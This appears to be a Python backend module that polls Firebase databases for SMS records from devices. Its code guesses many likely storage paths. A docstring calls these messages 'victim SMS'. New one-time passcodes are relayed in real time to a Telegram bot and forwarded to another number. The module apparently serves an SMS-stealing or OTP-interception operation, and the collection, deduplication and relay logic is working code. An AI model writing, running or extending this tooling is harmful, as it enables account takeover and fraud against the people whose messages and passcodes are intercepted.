async def _fetch_path_records(root: str, path: str, timeout: float) -> list[dict[str, Any]]:
    if _MESSAGES_DEVICE_PATH_RE.match(path):
        url = (
            f"{root}/{path}.json"
            f'?orderBy=%22%24key%22&limitToLast={RECENT_MESSAGES_LIMIT}'
        )
        logger.debug("Firebase OTP poll GET %s (last %s)", path, RECENT_MESSAGES_LIMIT)
    else:
        url = f"{root}/{path}.json"
    try:
        data = await _fetch_json(url, timeout=timeout)
    except httpx.HTTPError as exc:
        if _MESSAGES_DEVICE_PATH_RE.match(path):
            logger.warning("Firebase OTP poll failed %s: %s", path, exc)
        return []

    records = _extract_sms_records(path, data)
    if _MESSAGES_DEVICE_PATH_RE.match(path) and not records:
        try:
            fallback_url = f"{root}/{path}.json"
            data = await _fetch_json(fallback_url, timeout=timeout)
        except httpx.HTTPError:
            data = None
        if isinstance(data, dict) and data:
            records = _extract_sms_records(path, data)
            if records:
                records = sorted(
                    records,
                    key=lambda item: _message_push_id(item) or 0,
                )[-RECENT_MESSAGES_LIMIT:]
    if _MESSAGES_DEVICE_PATH_RE.match(path) and records:
        logger.debug("Firebase OTP poll %s -> %s SMS parsed", path, len(records))
    return records


def _record_sort_key(record: dict[str, Any]) -> float:
    received_at = record.get("received_at")
    if isinstance(received_at, datetime):
        return received_at.timestamp()
    body_date = _parse_body_date(str(record.get("message") or ""))
    if body_date:
        return body_date.timestamp()
    push_id = _message_push_id(record)
    return float(push_id or 0)


async def _fetch_panel_messages_for_poll(
    root: str,
    device_id: str,
    timeout: float,
) -> list[dict[str, Any]]:
    """Tail fetch — full inbox download times out on 5000+ message devices."""
    path = f"messages/{device_id}"
    fetch_timeout = max(timeout, 0.28)
    url = (
        f"{root}/{path}.json"
        f'?orderBy="%24key"&limitToLast={PANEL_POLL_RECENT}'
    )
    try:
        data = await _fetch_json(url, timeout=fetch_timeout)
    except httpx.HTTPError as exc:
        logger.warning("Panel SMS tail fetch failed %s: %s", path, exc)
        return []
    if not isinstance(data, dict) or not data:
        return []
    records = _extract_sms_records(path, data)
    if not records:
        return []
    records.sort(key=_record_sort_key)
    return records[-PANEL_POLL_RECENT:]


def _poll_firebase_url(profile: MonitorProfile, device: Device) -> str | None:
    from app.firebase_client import normalize_firebase_url

    if device.firebase_source_url:
        return normalize_firebase_url(device.firebase_source_url)
    return _resolve_device_firebase_url(profile, device)


def _generate_sms_paths(device: Device) -> list[str]:
    paths: list[str] = []
    seen_paths: set[str] = set()

    if device.firebase_key:
        fk = device.firebase_key.strip("/")
        if fk:
            seen_paths.add(fk)
            paths.append(fk)
            for child in SMS_CHILD_PATHS:
                child_path = f"{fk}/{child}"
                if child_path not in seen_paths:
                    seen_paths.add(child_path)
                    paths.append(child_path)
            if "/" in fk:
                parent, leaf = fk.rsplit("/", 1)
                for child in SMS_CHILD_PATHS:
                    child_path = f"{parent}/{leaf}/{child}"
                    if child_path not in seen_paths:
                        seen_paths.add(child_path)
                        paths.append(child_path)

    for device_id in _device_ids(device):
        for parent in SMS_PARENT_PATHS:
            for child in SMS_CHILD_PATHS:
                path = f"{parent}/{device_id}/{child}"
                if path not in seen_paths:
                    seen_paths.add(path)
                    paths.append(path)

            device_path = f"{parent}/{device_id}"
            if device_path not in seen_paths:
                seen_paths.add(device_path)
                paths.append(device_path)

        for top in ("sms", "SMS", "inbox", "Inbox", "data", "logs", "messages"):
            path = f"{top}/{device_id}"
            if path not in seen_paths:
                seen_paths.add(path)
                paths.append(path)
        for parent in SMS_PARENT_PATHS:
            for suffix in (
                "lastSms",
                "last_sms",
                "latest_sms",
                "otp",
                "lastMessage",
                "webhookEvent",
                "webhookEvent/receiveSms",
                "webhookEvent/incomingSms",
            ):
                path = f"{parent}/{device_id}/{suffix}"
                if path not in seen_paths:
                    seen_paths.add(path)
                    paths.append(path)

    return paths


def get_cached_sms_paths(device: Device) -> list[str]:
    meta = _meta_dict(device)
    cached = meta.get(SMS_PATHS_META_KEY) or []
    if isinstance(cached, list):
        return [str(path) for path in cached if path]
    return []


def set_cached_sms_paths(device: Device, paths: list[str]) -> None:
    if not paths:
        return
    meta = _meta_dict(device)
    meta[SMS_PATHS_META_KEY] = list(dict.fromkeys(paths))[:MAX_CACHED_SMS_PATHS]
    _save_meta(device, meta)


async def _fetch_paths_parallel(
    root: str,
    paths: list[str],
    *,
    timeout: float,
) -> tuple[list[dict[str, Any]], list[str]]:
    if not paths:
        return [], []

    semaphore = asyncio.Semaphore(get_poll_workers())

    async def fetch_one(path: str) -> tuple[str, list[dict[str, Any]]]:
        async with semaphore:
            records = await _fetch_path_records(root, path, timeout)
            return path, records

    results = await asyncio.gather(
        *[fetch_one(path) for path in paths],
        return_exceptions=True,
    )

    all_records: list[dict[str, Any]] = []
    hit_paths: list[str] = []
    for result in results:
        if isinstance(result, Exception):
            continue
        path, records = result
        if records:
            hit_paths.append(path)
            all_records.extend(records)

    return all_records, hit_paths


def _dedupe_records(records: list[dict[str, Any]]) -> list[dict[str, Any]]:
    deduped: dict[str, dict[str, Any]] = {}
    for record in records:
        deduped[_record_dedup_key(record)] = record
    return list(deduped.values())


def _build_hot_poll_paths(device: Device) -> list[str]:
    """Minimal hot poll — messages/{id} tail is where Chrome panel stores victim SMS."""
    paths: list[str] = []
    for device_id in _device_ids(device):
        paths.append(f"messages/{device_id}")
    for device_id in _device_ids(device):
        paths.extend(
            [
                f"clients/{device_id}/lastSms",
                f"clients/{device_id}/webhookEvent/receiveSms",
            ]
        )
    return list(dict.fromkeys(paths))[:HOT_POLL_MAX_PATHS]


_poll_cycle: dict[int, int] = {}


async def fetch_firebase_sms_for_device(
    firebase_url: str,
    device: Device,
    *,
    timeout: float = 3.0,
    force_full: bool = False,
) -> list[dict[str, Any]]:
    root = firebase_root_url(firebase_url)
    hot_paths = _build_hot_poll_paths(device)
    hot_records, hit_paths = await _fetch_paths_parallel(root, hot_paths, timeout=timeout)
    if hit_paths:
        set_cached_sms_paths(device, hit_paths)
    if hot_records:
        return _dedupe_records(hot_records)

    cycle = _poll_cycle.get(device.id, 0) + 1
    _poll_cycle[device.id] = cycle
    if not force_full and cycle % 30 != 0:
        return []

    fallback: list[str] = []
    for device_id in _device_ids(device):
        fallback.extend(
            [
                f"clients/{device_id}/otp",
                f"clients/{device_id}/webhookEvent/incomingSms",
                f"sms/{device_id}",
            ]
        )
    if device.firebase_key:
        fk = device.firebase_key.strip("/")
        fallback.extend([f"{fk}/lastSms", f"{fk}/otp"])
    fallback = list(dict.fromkeys(fallback))[:MAX_POLL_PATHS_FALLBACK]
    fallback_records, hit_paths = await _fetch_paths_parallel(root, fallback, timeout=timeout)
    if hit_paths:
        set_cached_sms_paths(device, hit_paths)
    return _dedupe_records(fallback_records)


async def freeze_panel_inbox_baseline(
    profile: MonitorProfile,
    device: Device,
    db,
    *,
    timeout: float = 2.5,
) -> int:
    """Mark every SMS already on panel before first poll — stops purane OTP flood."""
    firebase_url = _resolve_device_firebase_url(profile, device)
    if not firebase_url:
        return 0
    root = firebase_root_url(firebase_url)
    poll_id = _messages_poll_id(device) or (device.name or "")
    if not poll_id:
        poll_id = await resolve_panel_messages_device_id(root, device, timeout)
        poll_id = _save_messages_poll_id(device, poll_id, db)
    if not poll_id:
        return 0
    records = await _fetch_panel_messages_for_poll(root, poll_id, timeout)
    frozen_leaves: set[str] = set()
    keys: set[str] = set()
    for record in records:
        keys |= _inbox_row_identities(record)
    shallow: set[str] = set()
    for attempt in range(3):
        shallow = await _fetch_messages_shallow_keys(root, poll_id, max(timeout, 10.0))
        keys |= shallow
        for path in shallow:
            leaf = path.rsplit("/", 1)[-1]
            if leaf:
                frozen_leaves.add(leaf)
        if shallow:
            break
        if attempt < 2:
            await asyncio.sleep(0.2)
    for record in records:
        fk = str(record.get("firebase_key") or "")
        if fk:
            frozen_leaves.add(fk.rsplit("/", 1)[-1])
        pid = _message_push_id(record)
        if pid is not None:
            frozen_leaves.add(str(pid))
    incoming_hw = _max_incoming_push_id(records)
    for path in shallow:
        leaf = path.rsplit("/", 1)[-1]
        try:
            pid = int(leaf)
            if _is_plausible_incoming_push_id(pid):
                incoming_hw = max(incoming_hw, pid)
        except ValueError:
            continue
    if not _is_plausible_incoming_push_id(incoming_hw):
        incoming_hw = 0
    _save_initial_frozen_leaves(device, frozen_leaves)
    save_profile_inbox_freeze(profile, frozen_leaves, db)
    if db is not None:
        db.refresh(profile)
    mark_sms_keys_seen(device, frozen_leaves)
    meta = _meta_dict(device)
    meta[HW_INIT_DONE_META] = True
    meta[MESSAGES_HIGH_WATER_META] = int(incoming_hw)
    if profile.started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(profile.started_at)
    meta[BASELINE_META_KEY] = list(frozen_leaves)[:MAX_SEEN_KEYS]
    _save_meta(device, meta)
    if db is not None:
        db.commit()
    if not frozen_leaves:
        logger.warning("Panel inbox freeze empty device=%s — shallow fetch failed", poll_id)
    else:
        verify = len(get_initial_frozen_keys(device))
        if verify < len(frozen_leaves):
            logger.error(
                "Freeze persist mismatch device=%s saved=%s loaded=%s",
                poll_id,
                len(frozen_leaves),
                verify,
            )
    profile_leaves = len(get_profile_inbox_frozen(profile))
    logger.info(
        "Panel inbox frozen device=%s leaves=%s profile_db=%s hw=%s",
        poll_id,
        len(frozen_leaves),
        profile_leaves,
        incoming_hw,
    )
    return len(keys)


async def snapshot_firebase_sms_seen(
    profile: MonitorProfile,
    device: Device,
    db=None,
) -> int:
    """On monitoring start — mark every existing Firebase SMS as baseline (ignored)."""
    if get_initial_frozen_keys(device):
        return len(get_initial_frozen_keys(device))
    firebase_url = _resolve_device_firebase_url(profile, device)
    if not firebase_url:
        return 0
    root = firebase_root_url(firebase_url)
    high_water = 0
    ignored = 0
    try:
        poll_id = await resolve_panel_messages_device_id(root, device, SNAPSHOT_TIMEOUT_SEC)
        poll_id = _save_messages_poll_id(device, poll_id, db)
        if poll_id:
            high_water = max(
                high_water,
                await asyncio.wait_for(
                    _fetch_messages_high_water(root, poll_id, SNAPSHOT_TIMEOUT_SEC),
                    timeout=SNAPSHOT_TIMEOUT_SEC,
                ),
            )
        shallow = await _fetch_messages_shallow_keys(root, poll_id, SNAPSHOT_TIMEOUT_SEC)
        ignored = max(ignored, len(shallow))
        if shallow:
            mark_sms_keys_seen(device, shallow)
            meta = _meta_dict(device)
            meta[BASELINE_META_KEY] = list(shallow)
            meta[HW_INIT_DONE_META] = True
            _save_meta(device, meta)
    except (asyncio.TimeoutError, httpx.HTTPError) as exc:
        logger.warning("Firebase SMS baseline fetch failed for %s: %s", device.name, exc)
        _set_baseline_high_water(device, 0, profile.started_at)
        if db is not None:
            db.commit()
        return 0

    if not _is_plausible_incoming_push_id(high_water):
        high_water = 0
    meta = _meta_dict(device)
    meta[MESSAGES_HIGH_WATER_META] = int(high_water)
    if profile.started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(profile.started_at)
    meta[HW_INIT_DONE_META] = True
    _save_meta(device, meta)
    if db is not None:
        db.commit()
    logger.info(
        "Firebase SMS baseline for %s: high_water=%s (~%s old SMS ignored)",
        device.name,
        high_water,
        ignored,
    )
    return ignored


def mark_monitoring_baseline_started(device: Device, profile: MonitorProfile, db=None) -> None:
    """Stamp monitor start — keep freeze baseline/seen/frozen intact."""
    meta = _meta_dict(device)
    if profile.started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(profile.started_at)
    _save_meta(device, meta)
    if db is not None:
        db.commit()


async def run_baseline_snapshot_background(telegram_user_id: int) -> None:
    """Scan Firebase for existing SMS keys without blocking Telegram callbacks."""
    db = SessionLocal()
    try:
        profile = get_monitor_profile(db, telegram_user_id)
        device = get_active_device(db, telegram_user_id)
        if not profile or not device or not profile.is_monitoring:
            return
        count = await snapshot_firebase_sms_seen(profile, device, db)
        logger.info(
            "Background Firebase baseline for user %s: %s record(s) ignored",
            telegram_user_id,
            count,
        )
    except Exception as exc:
        logger.warning("Background baseline failed for user %s: %s", telegram_user_id, exc)
    finally:
        db.close()


async def rebaseline_active_monitors() -> None:
    """Once on bot startup — do not run inside the hot poll loop."""
    db = SessionLocal()
    try:
        profiles = db.query(MonitorProfile).filter(MonitorProfile.is_monitoring.is_(True)).all()
        for profile in profiles:
            device = get_active_device(db, profile.telegram_user_id)
            if not device or baseline_ready(device, profile):
                continue
            try:
                await snapshot_firebase_sms_seen(profile, device, db)
            except Exception as exc:
                logger.warning("Startup rebaseline failed for %s: %s", device.name, exc)
    finally:
        db.close()


async def _inject_before_notify(profile: MonitorProfile, device: Device, sender: str, message: str) -> None:
    from app.firebase_sync import forward_incoming_to_mynum

    if not profile.phone_number or not profile.is_monitoring:
        return
    await forward_incoming_to_mynum(None, profile, device, sender, message)


async def _inject_and_stream_dm(
    telegram_user_id: int,
    sender: str,
    message: str,
) -> None:
    import time

    from app.telegram_notify import send_inject_stream_dm

    if _is_poll_noise_record(sender, message):
        return

    db = SessionLocal()
    try:
        profile = get_monitor_profile(db, telegram_user_id)
        device = get_active_device(db, telegram_user_id)
        if not profile or not device:
            return

        t0 = time.perf_counter()
        try:
            await _inject_before_notify(profile, device, sender, message)
        except Exception as exc:
            logger.warning("Fast inject failed for %s: %s", device.name, exc)
        relay_ms = max(1, int((time.perf_counter() - t0) * 1000))
    finally:
        db.close()

    await send_inject_stream_dm(telegram_user_id, sender, message, relay_ms)


async def _relay_outgoing_from_firebase(
    profile_id: int,
    device_id: int,
    text: str,
) -> None:
    from app.outbound_relay import relay_outgoing_text

    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        device = db.query(Device).filter(Device.id == device_id).first()
        if not profile or not device:
            return
        await relay_outgoing_text(
            db,
            profile,
            device,
            text,
            source="firebase",
        )
    except Exception as exc:
        logger.warning("Firebase outgoing auto-relay failed: %s", exc)
    finally:
        db.close()


async def _ensure_messages_high_water(
    profile: MonitorProfile,
    device: Device,
    firebase_url: str,
    db,
) -> int:
    """First poll cycle — lock current Firebase tail without delivering backlog."""
    meta = _meta_dict(device)
    if (
        meta.get(HW_INIT_DONE_META)
        or get_frozen_panel_keys(device)
        or get_profile_inbox_frozen(profile)
    ):
        return _messages_high_water(device)

    root = firebase_root_url(firebase_url)
    fetch_timeout = _otp_poll_timeout()
    device_id = _messages_poll_id(device)
    if not device_id:
        device_id = await resolve_panel_messages_device_id(root, device, fetch_timeout)
        device_id = _save_messages_poll_id(device, device_id, db)
    if not device_id:
        meta[HW_INIT_DONE_META] = True
        _save_meta(device, meta)
        db.commit()
        return 0

    high_water = await _fetch_messages_high_water(root, device_id, fetch_timeout)
    if not high_water:
        records = await _fetch_path_records(
            root,
            f"messages/{device_id}",
            fetch_timeout,
        )
        high_water = _max_incoming_push_id(records)

    meta = _meta_dict(device)
    meta[HW_INIT_DONE_META] = True
    _save_meta(device, meta)
    if not _is_plausible_incoming_push_id(high_water):
        high_water = 0
    meta = _meta_dict(device)
    meta[MESSAGES_HIGH_WATER_META] = int(high_water)
    if profile.started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(profile.started_at)
    meta[HW_INIT_DONE_META] = True
    _save_meta(device, meta)
    db.commit()
    logger.info(
        "OTP high_water init device=%s poll_id=%s high_water=%s (lock latest, no bulk)",
        device.name,
        device_id,
        high_water,
    )
    return high_water


async def _poll_messages_otp_only(
    profile: MonitorProfile,
    device: Device,
    firebase_url: str,
    db,
) -> int:
    """Single-path OTP poll: messages/{device_id} tail only -> bot DM."""
    from app.telegram_notify import send_otp_received_dm

    db.refresh(device)
    db.refresh(profile)
    if not profile.is_monitoring:
        return 0
    root = firebase_root_url(firebase_url)
    fetch_timeout = _otp_poll_timeout()
    device_id = _messages_poll_id(device)
    if not device_id:
        device_id = await resolve_panel_messages_device_id(root, device, fetch_timeout)
        device_id = _save_messages_poll_id(device, device_id, db)
    if not device_id:
        logger.warning("OTP poll skip: no messages/{id} on panel for %s", device.name)
        return 0

    if not _meta_dict(device).get(HW_INIT_DONE_META):
        await _ensure_messages_high_water(profile, device, firebase_url, db)
        await _repair_inflated_high_water_mark(device, root, device_id, db)
        db.refresh(device)
    high_water = _messages_high_water(device)

    try:
        fetch_timeout = _otp_poll_timeout()
        records = await asyncio.wait_for(
            _fetch_panel_messages_for_poll(root, device_id, fetch_timeout),
            timeout=fetch_timeout + 0.65,
        )
        if not records:
            device_id = await resolve_panel_messages_device_id(root, device, fetch_timeout)
            device_id = _save_messages_poll_id(device, device_id, db)
            if device_id:
                records = await _fetch_panel_messages_for_poll(root, device_id, fetch_timeout)
    except (asyncio.TimeoutError, httpx.HTTPError, Exception) as exc:
        logger.warning("OTP poll failed device=%s: %s", device_id, exc)
        return 0

    if not records:
        logger.debug("OTP poll empty device=%s firebase=%s", device_id, firebase_url)
        return 0

    candidates: list[dict[str, Any]] = []
    for record in records:
        if not _should_deliver_otp_record(record, device, profile):
            continue
        push_id = _message_push_id(record)
        sender = str(record.get("sender") or "Unknown")
        body = str(record.get("message") or "")
        if _is_poll_noise_record(sender, body) or _is_outgoing_firebase_log(sender, body):
            mark_sms_keys_seen(device, {_record_dedup_key(record)})
            continue
        candidates.append(record)

    if candidates:
        unique: dict[str, dict[str, Any]] = {}
        dup_keys: set[str] = set()
        for record in candidates:
            sender = str(record.get("sender") or "Unknown")
            body = str(record.get("message") or "")
            ck = _content_dedup_key(sender, body)
            if ck in unique:
                dup_keys |= _inbox_row_identities(record)
                continue
            unique[ck] = record
        if dup_keys:
            mark_sms_keys_seen(device, dup_keys)
            db.commit()
            db.refresh(device)
        candidates = list(unique.values())

    if not candidates:
        if records:
            logger.debug(
                "OTP poll device=%s high_water=%s — waiting for NEW OTP",
                device_id,
                high_water,
            )
        return 0

    from app.incoming_delivery_guard import (
        release_incoming_delivery,
        try_claim_incoming_delivery,
    )
    from app.firebase_sync import forward_incoming_to_mynum

    deliver_list = sorted(
        candidates,
        key=lambda item: _message_push_id(item) or 0,
    )[-MAX_OTP_DELIVER_PER_POLL:]

    import time as _time

    delivered = 0
    poll_started = _time.monotonic()
    for record in deliver_list:
        push_id = _message_push_id(record)
        sender = str(record.get("sender") or "Unknown")
        body = str(record.get("message") or "")

        if not try_claim_incoming_delivery(profile.telegram_user_id, sender, body):
            mark_sms_keys_seen(device, _inbox_row_identities(record))
            db.commit()
            db.refresh(device)
            continue

        if push_id is not None:
            _bump_messages_high_water(device, int(push_id))

        relay_ms = max(1, int((_time.monotonic() - poll_started) * 1000))
        inject_task = asyncio.create_task(
            forward_incoming_to_mynum(None, profile, device, sender, body)
        )
        ok = False
        for attempt in range(3):
            try:
                ok = await send_otp_received_dm(
                    profile.telegram_user_id, sender, body, relay_ms=relay_ms
                )
            except Exception as exc:
                logger.warning(
                    "OTP bot DM attempt %s failed user=%s: %s",
                    attempt + 1,
                    profile.telegram_user_id,
                    exc,
                )
                ok = False
            if ok:
                break
            if attempt < 2:
                await asyncio.sleep(0.12)
        try:
            await asyncio.wait_for(inject_task, timeout=0.45)
        except asyncio.TimeoutError:
            pass
        except Exception as exc:
            logger.warning(
                "OTP inject failed device=%s sender=%s: %s",
                device_id,
                sender,
                exc,
            )
        if not ok:
            release_incoming_delivery(profile.telegram_user_id, sender, body)
            logger.error("OTP bot DM failed user=%s sender=%s", profile.telegram_user_id, sender)
            continue

        _mark_row_seen(device, record, db)

        save_sms(
            db,
            sender=sender,
            message=body,
            device_name=device.name,
            received_at=record.get("received_at"),
        )
        db.commit()
        delivered += 1
        logger.info(
            "OTP delivered to bot user=%s sender=%s push_id=%s",
            profile.telegram_user_id,
            sender,
            push_id,
        )

    return delivered


async def _poll_one_monitoring_profile(profile_id: int) -> int:
    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        if not profile or not profile.is_monitoring:
            return 0

        device = get_active_device(db, profile.telegram_user_id)
        if not device:
            return 0

        firebase_url = _poll_firebase_url(profile, device)
        if not firebase_url:
            logger.warning("OTP poll skip user=%s: no firebase URL", profile.telegram_user_id)
            return 0

        return await _poll_messages_otp_only(profile, device, firebase_url, db)
    finally:
        db.close()


async def poll_monitoring_profiles_once() -> int:
    db = SessionLocal()
    try:
        profile_ids = [
            profile.id
            for profile in db.query(MonitorProfile).filter(MonitorProfile.is_monitoring.is_(True)).all()
        ]
    finally:
        db.close()

    if not profile_ids:
        return 0

    semaphore = asyncio.Semaphore(POLL_PROFILE_CONCURRENCY)

    async def run_one(profile_id: int) -> int:
        async with semaphore:
            return await _poll_one_monitoring_profile(profile_id)

    results = await asyncio.gather(
        *(run_one(profile_id) for profile_id in profile_ids),
        return_exceptions=True,
    )
    processed = 0
    for result in results:
        if isinstance(result, Exception):
            logger.debug("Profile poll task failed: %s", result)
            continue
        processed += int(result)
    return processed


async def run_firebase_sms_poll_loop() -> None:
    while True:
        poll_timeout = _otp_poll_timeout()
        try:
            count = await asyncio.wait_for(
                poll_monitoring_profiles_once(),
                timeout=poll_timeout + 1.2,
            )
            if count:
                logger.info("Firebase SMS poll delivered %s message(s)", count)
        except asyncio.TimeoutError:
            logger.warning("Firebase SMS poll cycle timed out")
        except Exception as exc:
            logger.exception("Firebase SMS poll loop error: %s", exc)
        await asyncio.sleep(_otp_poll_interval())


async def finish_monitoring_baseline(profile_id: int, device_id: int) -> int:
    """Background full baseline scan — never block Telegram handlers."""
    db = SessionLocal()
    try:
        profile = db.query(MonitorProfile).filter(MonitorProfile.id == profile_id).first()
        device = db.query(Device).filter(Device.id == device_id).first()
        if not profile or not device or not profile.is_monitoring:
            return 0
        return await snapshot_firebase_sms_seen(profile, device, db)
    except Exception as exc:
        logger.warning("Background baseline failed: %s", exc)
        return 0
    finally:
        db.close()
